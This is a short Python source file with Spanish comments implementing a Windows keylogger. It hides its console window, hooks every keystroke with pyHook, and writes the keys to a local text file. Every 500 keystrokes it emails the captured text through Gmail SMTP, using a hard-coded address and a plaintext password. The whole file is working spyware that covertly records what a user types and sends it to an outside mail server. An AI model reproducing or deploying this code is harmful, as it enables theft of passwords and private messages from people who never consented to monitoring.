import win32console
import win32gui
import pythoncom,pyHook
import smtplib
import sys
 


win = win32console.GetConsoleWindow()
win32gui.ShowWindow(win,0)

#crea el archivo .txt 
f=open("d:\output.txt","w+")
f.close

#Variable que cuenta las tecas presionadas
count = 0



def send_email(message):

    try:
        
        # Datos
        fromaddr = 'geminis.vdo.peru@gmail.com'
        toaddrs = 'geminis.vdo.peru@gmail.com'
        username = 'geminis.vdo.peru@gmail.com'
        password = '10464799953@#.'

        # Enviando el correo
        server = smtplib.SMTP('smtp.gmail.com:587')
        server.starttls()
        server.login(username,password)
        server.sendmail(fromaddr, toaddrs, message)
        server.quit()

    except:

        pass



def OnKeyboardEvent(event):
    
    global count
    count += 1 
    #presiona CTRL+E para salir
    if event.Ascii==5:
        sys.exit(0)

    if event.Ascii !=0 or 8:
        #abre output.txt
        f=open('d:\output.txt','r+')
        buffer=f.read()
        f.close()        

        if len(buffer)==1:
            send_email("Arranco...")            

        elif  count == 500: 
            #Envia los ultimos 500 caracteres
            capturado = buffer[-500:].replace("n","")
            send_email(capturado)
            count = 0
          
        #abre output.txt escribe y suma nuevas pulsaciones
        f=open('d:\output.txt','w')
        keylogs=chr(event.Ascii)

        #si se presiona ENTER
        if event.Ascii==13:
            keylogs='n'

        #si se preciona ESPACIO 
        if event.Ascii==32:
            keylogs=''

        buffer+=keylogs
        f.write(buffer)
        f.close()

        
# crea el objeto hook manager
hm = pyHook.HookManager()
hm.KeyDown = OnKeyboardEvent
# set the hook
hm.HookKeyboard()
# wait forever
pythoncom.PumpMessages()